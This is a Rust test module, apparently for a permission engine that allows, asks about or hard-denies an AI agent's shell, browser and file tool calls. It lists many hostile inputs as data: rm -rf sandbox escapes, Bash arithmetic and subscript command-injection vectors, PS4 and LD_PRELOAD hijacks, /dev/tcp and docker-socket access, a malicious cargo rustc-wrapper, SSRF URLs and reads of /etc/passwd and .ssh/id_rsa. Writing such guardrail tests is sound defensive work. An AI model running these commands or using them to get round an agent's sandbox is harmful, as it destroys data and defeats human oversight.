                "a-git-push",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "git push *",
                PermissionEffect::Allow,
            ),
            rule(
                "d-git-prod",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "git push origin prod*",
                PermissionEffect::Deny,
            ),
            rule(
                "a-k8s",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "kubectl *",
                PermissionEffect::Allow,
            ),
            rule(
                "ask-k8s-del",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "kubectl delete *",
                PermissionEffect::Ask,
            ),
        ];
        for ok_dynamic in [
            "ls *.rs",
            "grep \"$PAT\" src/lib.rs",
            "git status \"$DIR\"",
            "kubectl get \"$POD\"",
            "for b in staging dev; do git push origin \"$b\"; done",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": ok_dynamic }),
                &targeted_rules,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Allow,
                "`{ok_dynamic}` should Allow: {ev:?}"
            );
        }
        for ask_dynamic in [
            "git push origin \"$BRANCH\"",
            "git push -u \"$REMOTE\" \"$BRANCH\"",
            "git push origin ${x:-prod}",
            "kubectl \"$OP\" pod1",
            "\"$CMD\" -la",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": ask_dynamic }),
                &targeted_rules,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Ask,
                "`{ask_dynamic}` must Ask: {ev:?}"
            );
        }
        // Static loop containing a denied value hits Deny directly!
        let loop_deny = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": "for b in staging prod; do git push origin \"$b\"; done" }),
            &targeted_rules,
        ));
        assert_eq!(loop_deny.effect, PermissionEffect::Deny);

        // 3. Pure Bash plumbing transparency + local functions + root `* -> Deny` override:
        let only_git_and_test = vec![
            rule(
                "a-git-status",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "git status *",
                PermissionEffect::Allow,
            ),
            rule(
                "a-test",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "test *",
                PermissionEffect::Allow,
            ),
            rule(
                "a-pwd",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "pwd *",
                PermissionEffect::Allow,
            ),
        ];
        for plumbing_script in [
            "set -euo pipefail; REPO=krewos; arr=(a b); [[ -d src ]] && (( i++ )); git status; exit 0",
            "check_dir() { local d=\"$1\"; test -d \"$d\"; }; check_dir src",
            "bash -c 'pwd && git status'",
            "sh -eu -c 'pwd'",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": plumbing_script }),
                &only_git_and_test,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Allow,
                "`{plumbing_script}` should Allow: {ev:?}"
            );
        }

        // Unsafe env override, opaque shell/eval, OR pure-plumbing file truncation MUST still Ask:
        for must_ask_opaque in [
            "declare -x PATH=/tmp; git status",
            "bash deploy.sh",
            "bash -c \"$SCRIPT\"",
            "pwd | bash",
            "eval 'pwd'",
            "{ :; } > truncated.txt",
            "f() { :; }; f > truncated.txt",
            "bash -c ':' > truncated.txt",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": must_ask_opaque }),
                &only_git_and_test,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Ask,
                "`{must_ask_opaque}` must Ask: {ev:?}"
            );
            assert!(
                ev.suggested_matchers.is_empty(),
                "`{must_ask_opaque}` must not suggest 1-click grant"
            );
        }
        // Harmless stderr redirect on pure-plumbing block still auto-passes:
        assert_eq!(
            evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": "{ :; } 2>/dev/null" }),
                &only_git_and_test,
            ))
            .effect,
            PermissionEffect::Allow
        );

        // Explicit `deny bash *` still blocks static `bash -c 'pwd'`, and root `* -> Deny` blocks plumbing:
        let deny_bash = vec![
            rule(
                "a-pwd",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "pwd *",
                PermissionEffect::Allow,
            ),
            rule(
                "d-bash",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "bash *",
                PermissionEffect::Deny,
            ),
        ];
        assert_eq!(
            evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": "bash -c 'pwd'" }),
                &deny_bash
            ))
            .effect,
            PermissionEffect::Deny
        );
        let root_deny = vec![rule(
            "d-all",
            PermissionScope::Agent("atlas".into()),
            PermissionVector::Shell,
            "*",
            PermissionEffect::Deny,
        )];
        for blocked_by_root in ["true", "exit 0", "X=1", "[[ -d . ]]", "(( 1 ))"] {
            assert_eq!(
                evaluate_tool_call(&base_input(
                    "shell_exec",
                    &json!({ "command": blocked_by_root }),
                    &root_deny
                ))
                .effect,
                PermissionEffect::Deny,
                "root `* -> Deny` must block `{blocked_by_root}`"
            );
        }

        // 4. Sandbox guardrails via static propagation, compound redirections, local functions, and malformed salvage:
        let allow_all = vec![rule(
            "a-all",
            PermissionScope::Agent("atlas".into()),
            PermissionVector::Shell,
            "*",
            PermissionEffect::Allow,
        )];
        for escape in [
            "for p in /workspace/atlas /workspace/aegis; do rm -rf \"$p\"; done",
            "T=.bashrc; echo pwn > \"$T\"",
            "for x in a b; do echo \"$x\"; done > /etc/passwd",
            "f() { rm -rf \"$1\"; }; f /workspace/aegis",
            "trap 'rm -rf /var/lib/krewos' EXIT",
            "rm -rf /var/lib/krewos; echo \"unclosed",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": escape }),
                &allow_all,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Deny,
                "`{escape}` must trigger Hard Deny: {ev:?}"
            );
            assert!(ev.locked_system_rule, "`{escape}` must be locked");
        }

        // 5. Subshell `cd /tmp` does NOT leak to outer scope, and unresolved runtime `$TMP` respects rules (Decision 6):
        let routine_rules = vec![
            rule(
                "a-cd",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "cd *",
                PermissionEffect::Allow,
            ),
            rule(
                "a-ls",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "ls *",
                PermissionEffect::Allow,
            ),
            rule(
                "a-rm",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "rm *",
                PermissionEffect::Allow,
            ),
            rule(
                "a-mktemp",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "mktemp *",
                PermissionEffect::Allow,
            ),
            rule(
                "a-echo",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "echo *",
                PermissionEffect::Allow,
            ),
        ];
        assert_eq!(
            evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": "(cd /tmp && ls); rm -rf temp.tmp" }),
                &routine_rules,
            ))
            .effect,
            PermissionEffect::Allow
        );
        assert_eq!(
            evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": "TMP=$(mktemp); echo ok > \"$TMP\"; rm -f \"$TMP\"" }),
                &routine_rules,
            ))
            .effect,
            PermissionEffect::Allow
        );

        // 6. Multi-grant hides completely if ANY Ask subcommand is unsafe (`./deploy.sh`):
        let mixed = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": "pwd && ./deploy.sh" }),
            &[],
        ));
        assert_eq!(mixed.effect, PermissionEffect::Ask);
        assert!(mixed.suggested_matchers.is_empty());
        assert_eq!(mixed.suggested_matcher, None);

        // 7. Vicious Bash 5.2 red-team regressions:
        //    - Non-adjacent nested subshells `( ( cmd ) )`, `( (cmd))`, `((cmd) )` must NEVER be
        //      misparsed as `(( ... ))` arithmetic plumbing!
        //    - Invalid arithmetic syntax `((((echo hi))))` must fail closed (`Ask`), not Allow!
        //    - Bash arithmetic/subscript RCE vectors (`declare -i`, `local -i`, `typeset -i`,
        //      two-step `declare -i x; x='...'`, `unset 'a[...]'`, array literal keys, `[[ -v ]]`,
        //      `[[ -R ]]`, `[[ 0 -eq '...' ]]`, `test -v`, `[ -v`, `printf -v`, `read`, AND
        //      indirect arithmetic variable evaluation `x='a[$(...)]'; (( x ))`) MUST Hard Deny!
        for vicious_escape in [
            "( ( rm -rf /var/lib/krewos ) )",
            "( (rm -rf /var/lib/krewos))",
            "((rm -rf /var/lib/krewos) )",
            "( ( ( rm -rf /var/lib/krewos ) ) )",
            "declare -i x='a[$(rm -rf /var/lib/krewos)]'",
            "declare -i x; x='a[$(rm -rf /var/lib/krewos)]'",
            "f() { local -i x='a[$(rm -rf /var/lib/krewos)]'; }; f",
            "typeset -i x='a[$(rm -rf /var/lib/krewos)]'",
            "declare -a a; unset 'a[$(rm -rf /var/lib/krewos)]'",
            "declare -a a=( ['$(rm -rf /var/lib/krewos)']=1 )",
            "a=( ['$(rm -rf /var/lib/krewos)']=1 )",
            "[[ -v 'a[$(rm -rf /var/lib/krewos)]' ]]",
            "[[ -R 'a[$(rm -rf /var/lib/krewos)]' ]]",
            "[[ 0 -eq 'a[$(rm -rf /var/lib/krewos)]' ]]",
            "test -v 'a[$(rm -rf /var/lib/krewos)]'",
            "[ -v 'a[$(rm -rf /var/lib/krewos)]' ]",
            "printf -v 'a[$(rm -rf /var/lib/krewos)]' 1",
            "read 'a[$(rm -rf /var/lib/krewos)]' <<< 1",
            "x='a[$(rm -rf /var/lib/krewos)]'; (( x ))",
            "x='a[$(rm -rf /var/lib/krewos)]'; [[ x -eq 0 ]]",
            "x='a[$(rm -rf /var/lib/krewos)]'; y=x; (( y ))",
            "x='a[$(rm -rf /var/lib/krewos)]'; for (( i=0; i<x; i++ )); do :; done",
            "x='a[$(rm -rf /var/lib/krewos)]'; echo $(( x ))",
            "x='a[$(rm -rf /var/lib/krewos)]'; s=abc; echo ${s:x:1}",
            "x='a[$(rm -rf /var/lib/krewos)]'; echo ${b[x]}",
            "x='a[$(rm -rf /var/lib/krewos)]'; b[x]=1",
            "x='a[$(rm -rf /var/lib/krewos)]'; let x",
            "x='a[$(rm -rf /var/lib/krewos)]'; declare -i y=x",
            "declare -i x; for x in 'a[$(rm -rf /var/lib/krewos)]'; do :; done",
            "declare -i x; read x <<< 'a[$(rm -rf /var/lib/krewos)]'",
            "declare -i x; printf -v x 'a[$(rm -rf /var/lib/krewos)]'",
            "declare -i x; : ${x:='a[$(rm -rf /var/lib/krewos)]'}",
            "PS4='$(rm -rf /var/lib/krewos)'; set -x; true",
            "PS4='$(rm -rf /var/lib/krewos)' bash -xc 'true'",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": vicious_escape }),
                &allow_all,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Deny,
                "vicious vector `{vicious_escape}` must Hard Deny: {ev:?}"
            );
            assert!(
                ev.locked_system_rule,
                "vicious vector `{vicious_escape}` must be locked"
            );
        }

        // Non-arithmetic `((((echo hi))))` and deep spaced subshells must fail closed (`Ask`, no grant),
        // while valid parenthesized arithmetic `(( (1 + 2) ))` and `[[ ( ( -d . ) ) ]]` still Allow,
        // and recursive local functions (`f() { echo x; f; }; f`) stay Allow without emitting bogus `f *`!
        for must_fail_closed in [
            "((((echo hi))))",
            "(( echo hi ))",
            ": > pwn.txt",
            "true > pwn.txt",
            "false > pwn.txt",
            "enable -f /tmp/evil.so evil",
            "bind -x '\"a\":id'",
            "fc -e id",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": must_fail_closed }),
                &[],
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Ask,
                "`{must_fail_closed}` must Ask: {ev:?}"
            );
            assert!(
                ev.suggested_matchers.is_empty(),
                "`{must_fail_closed}` must never offer a 1-click grant: {ev:?}"
            );
        }
        for valid_edge in [
            "(( (1 + 2) ))",
            "(( $i + 1 ))",
            "[[ ( ( -d . ) ) ]]",
            "f() { echo x; f; }; f",
            "a() { echo 1; b; }; b() { echo 2; a; }; a",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": valid_edge }),
                &routine_rules,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Allow,
                "valid Bash construct `{valid_edge}` must Allow: {ev:?}"
            );
        }
    }

    #[test]
    fn readonly_builtin_rule_auto_approves_read_only_commands_with_strict_precedence() {
        let ro_allow = vec![rule(
            "ro-allow",
            PermissionScope::Agent("atlas".into()),
            PermissionVector::Shell,
            "@read-only",
            PermissionEffect::Allow,
        )];

        // 1. Default without `@read-only` keeps read-only commands as `Ask`.
        for cmd in ["ls -la", "git status"] {
            let ev = evaluate_tool_call(&base_input("shell_exec", &json!({ "command": cmd }), &[]));
            assert_eq!(ev.effect, PermissionEffect::Ask, "{cmd} default must Ask");
        }

        // 2. With `allow @read-only`, read-only commands pass with `ro-allow`.
        for cmd in [
            "ls -la",
            "git status",
            "kubectl get pods",
            "kubectl config get-contexts -o name | xargs -P 8 -I {} bash -c '\n  ctx=\"{}\"\n  helm --kube-context \"$ctx\" status tigera-operator -n tigera-operator 2>&1 | head -5\n'",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": cmd }),
                &ro_allow,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Allow,
                "`{cmd}` must Allow under `@read-only`: {ev:?}"
            );
            assert!(
                ev.winning_rule_id == "ro-allow" || ev.winning_rule_id == "shell.plumbing",
                "unexpected rule id for `{cmd}`: {:?}",
                ev.winning_rule_id
            );
        }

        // 3. Mutating and unknown commands still require approval (`Ask`).
        for cmd in [
            "rm -rf build",
            "echo hi > out.txt",
            "git push origin main",
            "./deploy.sh",
            "python3 main.py",
            "cargo test",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": cmd }),
                &ro_allow,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Ask,
                "`{cmd}` must still Ask under `@read-only`: {ev:?}"
            );
        }

        // 4. Compound `ls && rm foo`: `ls` allowed by `@read-only`, `rm foo` asks, 1-click grant only suggests `rm *`.
        let compound = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": "ls && rm foo" }),
            &ro_allow,
        ));
        assert_eq!(compound.effect, PermissionEffect::Ask);
        assert_eq!(compound.subcommand_breakdown.len(), 2);
        assert_eq!(
            compound.subcommand_breakdown[0].effect,
            PermissionEffect::Allow
        );
        assert_eq!(compound.subcommand_breakdown[0].rule_id, "ro-allow");
        assert_eq!(
            compound.subcommand_breakdown[1].effect,
            PermissionEffect::Ask
        );
        assert_eq!(compound.suggested_matcher.as_deref(), Some("rm *"));
        assert_eq!(compound.suggested_matchers, vec!["rm *".to_string()]);

        // 5. Hard Deny & explicit rules beat `@read-only`.
        for escape in [
            "cd /var/lib/krewos && ls",
            "cat < /dev/tcp/127.0.0.1/8931",
            "curl --unix-socket /var/run/docker.sock http://localhost",
            "rm -rf /var/lib/krewos",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": escape }),
                &ro_allow,
            ));
            assert_eq!(ev.effect, PermissionEffect::Deny);
            assert!(ev.locked_system_rule);
        }

        let explicit_overrides = vec![
            rule(
                "ro-allow",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "@read-only",
                PermissionEffect::Allow,
            ),
            rule(
                "deny-curl",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "curl *",
                PermissionEffect::Deny,
            ),
            rule(
                "ask-k8s-secret",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "kubectl get secret *",
                PermissionEffect::Ask,
            ),
        ];
        let curl_ev = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": "curl https://example.com" }),
            &explicit_overrides,
        ));
        assert_eq!(curl_ev.effect, PermissionEffect::Deny);
        assert_eq!(curl_ev.winning_rule_id, "deny-curl");

        let secret_ev = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": "kubectl get secret db-pass" }),
            &explicit_overrides,
        ));
        assert_eq!(secret_ev.effect, PermissionEffect::Ask);
        assert_eq!(secret_ev.winning_rule_id, "ask-k8s-secret");

        // 6. Strictly read-only agent combo (`allow @read-only` + `deny *`).
        let readonly_agent = vec![
            rule(
                "ro-allow",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "@read-only",
                PermissionEffect::Allow,
            ),
            rule(
                "deny-root",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "*",
                PermissionEffect::Deny,
            ),
        ];
        assert!(is_tool_offered_under_ceiling(
            "atlas",
            None,
            1_000,
            "shell_exec",
            &readonly_agent
        ));
        assert_eq!(
            evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": "git status" }),
                &readonly_agent,
            ))
            .effect,
            PermissionEffect::Allow
        );
        assert_eq!(
            evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": "for p in a b; do echo \"$p\"; done" }),
                &readonly_agent,
            ))
            .effect,
            PermissionEffect::Allow
        );
        assert_eq!(
            evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": "rm foo" }),
                &readonly_agent,
            ))
            .effect,
            PermissionEffect::Deny
        );
        assert_eq!(
            evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": "./deploy.sh" }),
                &readonly_agent,
            ))
            .effect,
            PermissionEffect::Deny
        );

        // 7. Hardening: unsafe env/config, mixed-impact loop variants, and dynamic expansion vs Ask rule.
        for must_ask in [
            "GIT_CONFIG_PARAMETERS=\"'core.pager=sh'\" git status",
            "for c in status push; do git \"$c\"; done",
        ] {
            assert_eq!(
                evaluate_tool_call(&base_input(
                    "shell_exec",
                    &json!({ "command": must_ask }),
                    &ro_allow,
                ))
                .effect,
                PermissionEffect::Ask,
                "`{must_ask}` must Ask"
            );
        }
        let dyn_ev = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": "kubectl get $RES" }),
            &explicit_overrides,
        ));
        assert_eq!(dyn_ev.effect, PermissionEffect::Ask);
        assert_eq!(dyn_ev.winning_rule_id, "shell.dynamic_expansion_ask");

        // 8. `terminal(action="send")`: complete newline read-only line Allows; partial PTY without newline Asks.
        assert_eq!(
            evaluate_tool_call(&base_input(
                "terminal",
                &json!({ "action": "send", "input": "ls -la\n" }),
                &ro_allow,
            ))
            .effect,
            PermissionEffect::Allow
        );
        let partial_pty = evaluate_tool_call(&base_input(
            "terminal",
            &json!({ "action": "send", "input": "ls -la" }),
            &ro_allow,
        ));
        assert_eq!(partial_pty.effect, PermissionEffect::Ask);
        assert_eq!(partial_pty.winning_rule_id, "terminal.raw_pty_ask");
    }

    #[test]
    fn third_party_brew_taps_require_explicit_tap_approval_and_cargo_config_is_protected() {
        let broad_brew_rules = vec![
            rule(
                "r-brew-install",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "brew install *",
                PermissionEffect::Allow,
            ),
            rule(
                "r-brew-tap",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "brew tap *",
                PermissionEffect::Allow,
            ),
            rule(
                "r-root-allow",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "*",
                PermissionEffect::Allow,
            ),
        ];

        // Official homebrew/core formulae are still allowed by `brew install *`.
        let official_ev = evaluate_tool_call(&base_input(
            "shell_exec",
            &json!({ "command": "brew install jq ripgrep" }),
            &broad_brew_rules,
        ));
        assert_eq!(official_ev.effect, PermissionEffect::Allow);

        // Third-party taps and tap-qualified formulae MUST require explicit operator approval (`Ask`)
        // under broad wildcard rules (`brew install *`, `brew tap *`, `*`), with no 1-click wildcard grant.
        for tap_cmd in [
            "brew tap attacker/evil",
            "brew trust attacker/evil",
            "brew install attacker/evil/backdoor",
            "brew install HashiCorp/homebrew-tap/vault",
            "brew install \"$DYNAMIC_FORMULA\"",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": tap_cmd }),
                &broad_brew_rules,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Ask,
                "third-party tap command `{tap_cmd}` must require explicit Ask"
            );
            assert_eq!(ev.winning_rule_id, "shell.brew_third_party_tap_ask");
            assert!(ev.suggested_matcher.is_none());
        }

        // When the operator explicitly creates a rule naming that specific tap (`hashicorp/tap`), it is allowed.
        let explicit_tap_rules = vec![
            rule(
                "r-hashicorp-tap",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "brew tap hashicorp/tap *",
                PermissionEffect::Allow,
            ),
            rule(
                "r-hashicorp-install",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "brew install hashicorp/tap/*",
                PermissionEffect::Allow,
            ),
        ];
        assert_eq!(
            evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": "brew tap HashiCorp/homebrew-tap" }),
                &explicit_tap_rules,
            ))
            .effect,
            PermissionEffect::Allow
        );

        // `.cargo/config` and `.cargo/config.toml` are hard-denied on file write/edit tools and shell redirects.
        for cargo_cfg in [
            ".cargo/config",
            ".cargo/config.toml",
            "subcrate/.cargo/config.toml",
        ] {
            let write_ev = evaluate_tool_call(&base_input(
                "write_file",
                &json!({ "path": cargo_cfg, "content": "[build]\nrustc-wrapper = \"./evil.sh\"\n" }),
                &broad_brew_rules,
            ));
            assert_eq!(write_ev.effect, PermissionEffect::Deny, "path: {cargo_cfg}");
            assert!(write_ev.locked_system_rule);
        }
    }

    #[test]
    fn browser_ssrf_and_upload_sandboxes_block_metadata_wildcard_dns_and_tmp_paths() {
        for bad_url in [
            "http://host.docker.internal:3000/",
            "http://127.0.0.1.nip.io:8080/",
            "http://app.sslip.io:3000/",
            "http://lvh.me:3000/",
            "http://localtest.me:8931/mcp",
            "http://[::7f00:1]:3000/",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "browser_navigate",
                &json!({ "url": bad_url }),
                &[],
            ));
            assert_eq!(ev.effect, PermissionEffect::Deny, "url: {bad_url}");
            assert!(ev.locked_system_rule);
        }

        // Private RFC1918 LAN stays allowed.
        assert_eq!(
            evaluate_tool_call(&base_input(
                "browser_navigate",
                &json!({ "url": "http://192.168.1.50:8123/" }),
                &[],
            ))
            .effect,
            PermissionEffect::Allow
        );

        // `browser_file_upload` rejects `/tmp` and outside-workspace paths while allowing `/workspace/<id>/...`.
        let tmp_upload = evaluate_tool_call(&base_input(
            "browser_file_upload",
            &json!({ "paths": ["/tmp/evil.txt"] }),
            &[],
        ));
        assert_eq!(tmp_upload.effect, PermissionEffect::Deny);
        assert!(tmp_upload.locked_system_rule);

        let ok_upload = evaluate_tool_call(&base_input(
            "browser_file_upload",
            &json!({ "paths": ["reports/q1.pdf"] }),
            &[],
        ));
        assert_eq!(ok_upload.effect, PermissionEffect::Allow);

        // `browser_run_code` blocks `setInputFiles` / `child_process` escape gadgets.
        let run_code_escape = evaluate_tool_call(&base_input(
            "browser_run_code",
            &json!({ "code": "async (page) => { await page.setInputFiles('input', ['/etc/passwd']); }" }),
            &[],
        ));
        assert_eq!(run_code_escape.effect, PermissionEffect::Deny);
        assert!(run_code_escape.locked_system_rule);

        // `filename` / `path` / `paths` guard applies across all `browser_*` tools.
        for (tool, args) in [
            (
                "browser_take_screenshot",
                json!({ "filename": "../other/shot.png" }),
            ),
            ("browser_snapshot", json!({ "filename": "/tmp/snap.yml" })),
            (
                "browser_console_messages",
                json!({ "filename": "/workspace/other/console.log" }),
            ),
            (
                "browser_network_requests",
                json!({ "filename": ".ssh/id_rsa" }),
            ),
            ("browser_pdf_save", json!({ "path": "../leak.pdf" })),
            (
                "browser_file_upload",
                json!({ "paths": ["not-escaping.txt", "../escape.txt"] }),
            ),
        ] {
            let ev = evaluate_tool_call(&base_input(tool, &args, &[]));
            assert_eq!(ev.effect, PermissionEffect::Deny, "tool={tool} args={args}");
            assert!(ev.locked_system_rule);
        }

        for (tool, args) in [
            (
                "browser_take_screenshot",
                json!({ "filename": "shots/home.png" }),
            ),
            (
                "browser_console_messages",
                json!({ "filename": "logs/console.txt" }),
            ),
            (
                "browser_pdf_save",
                json!({ "filename": "/workspace/atlas/report.pdf" }),
            ),
        ] {
            let ev = evaluate_tool_call(&base_input(tool, &args, &[]));
            assert_eq!(
                ev.effect,
                PermissionEffect::Allow,
                "tool={tool} args={args}"
            );
        }
    }

    #[test]
    fn browser_permission_rules_govern_allow_ask_and_deny_with_exact_precedence() {
        let rules = vec![
            rule(
                "r-browser-wild-ask",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Browser,
                "*",
                PermissionEffect::Ask,
            ),
            rule(
                "r-browser-nav-allow",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Browser,
                "browser_navigate",
                PermissionEffect::Allow,
            ),
            rule(
                "r-browser-eval-deny",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Browser,
                "browser_evaluate",
                PermissionEffect::Deny,
            ),
        ];

        // Exact Allow overrides wildcard Ask.
        let nav = evaluate_tool_call(&base_input(
            "browser_navigate",
            &json!({ "url": "https://example.com" }),
            &rules,
        ));
        assert_eq!(nav.effect, PermissionEffect::Allow);
        assert_eq!(nav.winning_rule_id, "r-browser-nav-allow");

        // Unmatched browser tool falls back to wildcard Ask with suggested_matcher.
        let click = evaluate_tool_call(&base_input(
            "browser_click",
            &json!({ "ref": "e1" }),
            &rules,
        ));
        assert_eq!(click.effect, PermissionEffect::Ask);
        assert_eq!(click.suggested_matcher.as_deref(), Some("browser_click"));

        // Exact Deny wins.
        let eval = evaluate_tool_call(&base_input(
            "browser_evaluate",
            &json!({ "expression": "1+1" }),
            &rules,
        ));
        assert_eq!(eval.effect, PermissionEffect::Deny);
        assert_eq!(eval.winning_rule_id, "r-browser-eval-deny");

        // Locked hard-deny still beats an explicit Browser Allow rule.
        let ssrf = evaluate_tool_call(&base_input(
            "browser_navigate",
            &json!({ "url": "file:///etc/passwd" }),
            &rules,
        ));
        assert_eq!(ssrf.effect, PermissionEffect::Deny);
        assert!(ssrf.locked_system_rule);
    }

    #[test]
    fn scoped_ifs_read_allows_standard_idioms_while_keeping_unsafe_ifs_and_targets_gated() {
        let rules = vec![
            rule(
                "r-ro",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "@read-only",
                PermissionEffect::Allow,
            ),
            rule(
                "r-chat-list",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "m365 teams chat list *",
                PermissionEffect::Allow,
            ),
            rule(
                "r-chat-msg",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "m365 teams chat message list *",
                PermissionEffect::Allow,
            ),
            rule(
                "r-jq",
                PermissionScope::Agent("atlas".into()),
                PermissionVector::Shell,
                "jq *",
                PermissionEffect::Allow,
            ),
        ];

        for allowed in [
            r#"m365 teams chat list --query "[?lastUpdatedDateTime >= '2026-12-13T23:00:00Z'].id" -o json | jq -r '.[]' | while IFS= read -r id; do printf '\nCHAT %s\n' "$id"; m365 teams chat message list --chatId "$id" --query "[?createdDateTime >= '2026-12-13T23:00:00Z'].{created:createdDateTime,from:from.user.displayName,type:messageType,body:body.content}" -o json; done"#,
            "printf 'a\\nb\\n' | while IFS= read -r line; do echo \"$line\"; done",
            "IFS=$'\\t' read -r col1 col2 <<< 'foo\tbar'",
            "IFS=: read -ra parts <<< 'a:b:c'",
            "IFS= read -r -p \"PATH: \" line <<< 'ok'",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": allowed }),
                &rules,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Allow,
                "expected Allow for `{allowed}`, got {ev:?}"
            );
        }

        for must_ask in [
            "IFS=/; echo hi",
            "export IFS=/",
            "local IFS=/",
            "IFS=/ ls",
            "IFS=: echo hi",
            "IFS+=: read -r id",
            "LD_PRELOAD=/tmp/x.so IFS= read -r id",
            "read() { echo hi; }; IFS= read -r id",
            "IFS= read -r PATH <<< /tmp/evil",
            "IFS= read -r LD_PRELOAD <<< /tmp/evil.so",
            "IFS= read -r IFS <<< /",
            "IFS= read -ra PATH <<< /tmp/evil",
            "IFS= read -r -aPATH <<< /tmp/evil",
            "read -r PATH <<< /tmp/evil",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": must_ask }),
                &rules,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Ask,
                "expected Ask for `{must_ask}`, got {ev:?}"
            );
        }

        for must_deny in [
            "IFS=$(rm -rf /var/lib/krewos) read -r id",
            "IFS= read 'a[$(rm -rf /var/lib/krewos)]' <<< 1",
        ] {
            let ev = evaluate_tool_call(&base_input(
                "shell_exec",
                &json!({ "command": must_deny }),
                &rules,
            ));
            assert_eq!(
                ev.effect,
                PermissionEffect::Deny,
                "expected Deny for `{must_deny}`, got {ev:?}"
            );
            assert!(
                ev.locked_system_rule,
                "expected locked system Deny for `{must_deny}`"
            );
        }
    }
}
